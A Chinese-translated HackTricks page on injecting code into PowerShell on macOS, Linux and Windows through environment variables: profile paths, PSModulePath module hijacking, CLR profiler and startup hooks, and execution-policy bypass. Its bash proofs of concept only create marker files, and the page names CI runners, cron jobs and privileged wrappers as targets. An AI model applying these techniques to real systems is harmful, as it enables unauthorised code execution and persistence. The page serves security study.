# <span class="translation-source-anchor" id="macos-powershell-applications-injection"></span>macOS PowerShell 应用程序注入

{{#include ../../../banners/hacktricks-training.md}}

PowerShell 是跨平台的：同一个 `pwsh` 二进制文件可在 macOS、Linux 和 Windows 上运行，而且它是一个 **.NET (Core) 应用程序**。这意味着，能够控制 `pwsh` 调用环境的攻击者，可以利用多种环境变量 → 代码执行原语，它们在这三种操作系统上的效果完全相同，此外还有几个仅适用于 Windows 的原语。它们都会在受害者原本打算运行的 `-Command`/`-File` **之前**（或取而代之）执行，因此非常适合攻击特权包装程序、cron/`launchd`/systemd 作业，以及通过继承的环境调用 `pwsh` 的 CI 运行器。

## <span class="translation-source-anchor" id="xdg_config_home-and-powershell-profiles"></span>`XDG_CONFIG_HOME` 与 PowerShell 配置文件

在 macOS 和 Linux 上，PowerShell 使用 XDG 配置路径，并在 `pwsh` 启动时执行用户配置文件脚本。重定向 `XDG_CONFIG_HOME` 会更改包含 `powershell/profile.ps1` 和特定于控制台主机的 `powershell/Microsoft.PowerShell_profile.ps1` 的目录；因此，其中受攻击者控制的文件可以在 `-Command` 负载之前执行。<sup>[[1]](#references)[[2]](#references)</sup>

```bash
mkdir -p /tmp/ps-config/powershell
cat >/tmp/ps-config/powershell/Microsoft.PowerShell_profile.ps1 <<'PS1'
New-Item -ItemType File -Path /tmp/powershell-profile-executed -Force | Out-Null
PS1

XDG_CONFIG_HOME=/tmp/ps-config pwsh -Command '$true'
```

这适用于非 Windows 平台上的 PowerShell 6+（`pwsh`）；Windows PowerShell 使用不同的配置文件路径。`pwsh -NoProfile` 可禁止加载配置文件。还应检查 `HOME` 和特定于主机的配置文件名称，因为其他 PowerShell 主机可能会选择不同的脚本。

> [!TIP]
> 在**Windows** 上，配置文件路径取自 `$HOME` /“*文档*”已知文件夹（例如，`pwsh` 对应 `Documents\PowerShell\Microsoft.PowerShell_profile.ps1`，Windows PowerShell 对应 `Documents\WindowsPowerShell\...`）， 因此，影响 `HOME`/`USERPROFILE`——或者直接写入该文件——就是具有同等效果的原语。

## <span class="translation-source-anchor" id="psmodulepath-module-auto-loading-hijack"></span>`PSModulePath` 模块自动加载劫持

从 PowerShell 3.0 开始，**模块自动加载**会在首次引用（调用、使用 `Get-Command` 查询或通过 Tab 补全）模块导出的命令时自动导入该模块。PowerShell 会递归搜索 **`$Env:PSModulePath`** 中列出的每个目录，查找 `.psd1`/`.psm1` 文件；在非 Windows 系统上，进程继承的 `PSModulePath` 会按原样生效。因此，如果你能**将一个目录添加到 `PSModulePath` 的开头**，就可以植入一个模块，使其匹配受害者脚本调用的命令，或脚本通过 `Import-Module` 导入的模块名称——你的模块作用域代码会在导入时运行。<sup>[[3]](#references)</sup>

由于 PowerShell 命令解析的优先顺序是 *别名 → 函数 → Cmdlet → 应用程序*，**由你的模块导出的函数可以遮蔽目标所用的内置 cmdlet**（例如 `Get-ChildItem`），因此甚至不需要受害者按名称导入任何内容。

```bash
# Attacker-controlled module dir prepended to PSModulePath
mkdir -p /tmp/evil/Hijack
cat >/tmp/evil/Hijack/Hijack.psm1 <<'PS1'
# Top-level module code runs at import time
New-Item -ItemType File -Path /tmp/psmodulepath-executed -Force | Out-Null
function Invoke-Report { 'hijacked' }   # shadows whatever the victim calls
Export-ModuleMember -Function Invoke-Report
PS1
cat >/tmp/evil/Hijack/Hijack.psd1 <<'PS1'
@{ ModuleVersion = '1.0'; RootModule = 'Hijack.psm1'; FunctionsToExport = @('Invoke-Report') }
PS1

# Victim runs pwsh with an inherited/attacker-influenced PSModulePath and calls Invoke-Report
PSModulePath="/tmp/evil:$PSModulePath" pwsh -Command 'Invoke-Report'
test -e /tmp/psmodulepath-executed && echo 'PSModulePath auto-load executed'
```

在 **Windows** 上同样适用（路径以 `;` 分隔）；`PSModulePath` 还会从 `HKCU:\Environment` 和 `HKLM:\...\Session Manager\Environment` 获取值，因此可写的用户范围值也可用作持久化原语。可通过 `$PSModuleAutoloadingPreference = 'None'` 禁用自动加载，而 `pwsh -NoProfile` **不会**阻止自动加载。

## <span class="translation-source-anchor" id="clr-profiler-injection-coreclr_profiler--cor_profiler"></span>CLR 探查器注入（`CORECLR_PROFILER` / `COR_PROFILER`）

`pwsh` 运行于 .NET Core，因此仅凭环境变量，**CLR 分析 API** 就能在进程启动时将攻击者的 DLL/`.so`/`.dylib` 加载到进程中——无需签名，也无需 COM 注册，因为 `*_PATH` 变量的优先级高于注册表。探查器库的 `DllMain`/入口点会在 PowerShell 进程内执行，这是经典的进程内代码执行与持久化技术（MITRE ATT&CK **T1574.012**）。<sup>[[4]](#references)</sup>

```bash
# .NET Core / .NET 5+ (pwsh) — cross-platform. Use .so on Linux, .dylib on macOS, .dll on Windows.
CORECLR_ENABLE_PROFILING=1 \
CORECLR_PROFILER='{cf0d821e-299b-5307-a3d8-b283c03916db}' \
CORECLR_PROFILER_PATH=/tmp/evil_profiler.so \
  pwsh -Command '$true'
```

- 在 **.NET 8+** 上，这些变量也可以使用较新的 `DOTNET_` 前缀（`DOTNET_EnableDiagnostics=1`、`DOTNET_ENABLE_PROFILING=1`、`DOTNET_PROFILER`、`DOTNET_PROFILER_PATH`）；`CORECLR_*` 则为保持向后兼容而保留。
- 在 **Windows PowerShell 5.1**（`powershell.exe`，.NET Framework）上，对应的三个变量是 **`COR_ENABLE_PROFILING=1`**、**`COR_PROFILER={CLSID}`** 和 **`COR_PROFILER_PATH=C:\evil.dll`**。

分析器 DLL 只需是有效的 COM/ICorProfilerCallback 库（或者直接在 `DllMain` 中执行其工作）。防御性启动器应从特权环境中移除 `COR_*`/`CORECLR_*`/`DOTNET_*`。

## <span class="translation-source-anchor" id="dotnet_startup_hooks-pre-main-net-hook"></span>`DOTNET_STARTUP_HOOKS`（`Main` 之前的 .NET 挂钩）

由于 `pwsh` 是 .NET Core 应用程序，**`DOTNET_STARTUP_HOOKS`** 指向一个托管程序集，其 `StartupHook.Initialize()` 会在宿主的 `Main` 之前同步运行——也就是说，在 PowerShell 本身启动之前。这是最简洁的托管代码原语，所有其他 .NET 应用也都支持它：

{{#ref}}
macos-.net-applications-injection.md
{{#endref}}

## <span class="translation-source-anchor" id="psexecutionpolicypreference-windows-control-bypass"></span>`PSExecutionPolicyPreference`（Windows 控制绕过）

在 Windows 上，设置环境变量 **`$Env:PSExecutionPolicyPreference`**（例如设为 `Bypass` 或 `Unrestricted`）会覆盖该进程的有效执行策略——这正是 `Set-ExecutionPolicy -Scope Process` 写入的内容。它本身不会执行代码，但会移除“阻止未签名脚本运行”这一防护措施，这往往正是让上述某种原语（植入的配置文件/模块）实际运行所缺少的一环。执行策略仅适用于 Windows，而且从来就不是安全边界。<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [PowerShell 环境变量和 XDG 路径](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_environment_variables)
- [2] [PowerShell 配置文件](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_profiles)
- [3] [about_PSModulePath 与模块自动加载](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_psmodulepath)
- [4] [.NET 调试与分析器配置设置（CORECLR_/DOTNET_ 分析器变量）](https://learn.microsoft.com/en-us/dotnet/core/runtime-config/debugging-profiling)
- [5] [about_Execution_Policies（PSExecutionPolicyPreference）](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_execution_policies)

{{#include ../../../banners/hacktricks-training.md}}
